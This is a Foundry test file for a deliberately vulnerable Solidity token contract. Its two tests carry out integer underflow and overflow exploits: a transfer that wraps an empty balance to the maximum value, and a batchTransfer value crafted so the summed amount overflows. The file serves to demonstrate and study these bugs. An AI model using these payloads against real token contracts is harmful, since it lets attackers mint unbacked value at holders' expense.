// SPDX-License-Identifier: MIT
pragma solidity 0.7.6;

import "forge-std/Test.sol";
import "../src/VulnerableToken.sol";

contract VulnerableTokenTest is Test {
    VulnerableToken token;

    address attacker = address(0xBEEF);
    address receiver1 = address(0x1);
    address receiver2 = address(0x2);

    function setUp() public {
        token = new VulnerableToken();
    }

    // This allows anyone to give themselves unlimited tokens
    function testTransferUnderflow() public {
        assertEq(token.balances(attacker), 0);

        // Attack: Attacker calls transfer to send 1 token they don't have
        vm.prank(attacker);
        token.transfer(receiver1, 1);

        // Verify: Attacker's balance underflowed to maximum uint256
        uint256 attackerBalance = token.balances(attacker);
        assertEq(attackerBalance, type(uint256).max);

        // Attacker effectively has unlimited tokens
        assertGt(attackerBalance, 1e30);

        // Receiver got the 1 token
        assertEq(token.balances(receiver1), 1);
    }

    // The  attacker distributes massive amounts of tokens to multiple addresses while spending nothing.
    function testBatchTransferOverflow() public {
        token.mint(attacker, 20);

        address[] memory receivers = new address[](2);
        receivers[0] = receiver1;
        receivers[1] = receiver2;

        uint256 value = (type(uint256).max / 2) + 1 + 10;

        // Verify the overflow math works
        uint256 totalAmount = receivers.length * value;
        assertEq(totalAmount, 20);

        // Execute the attack
        vm.prank(attacker);
        token.batchTransfer(receivers, value);

        // Verify: Each receiver has a massive token balance
        assertEq(token.balances(receiver1), value);
        assertEq(token.balances(receiver2), value);
        assertGt(token.balances(receiver1), 1e30);
        assertGt(token.balances(receiver2), 1e30);

        assertEq(token.balances(attacker), 0);
    }
}
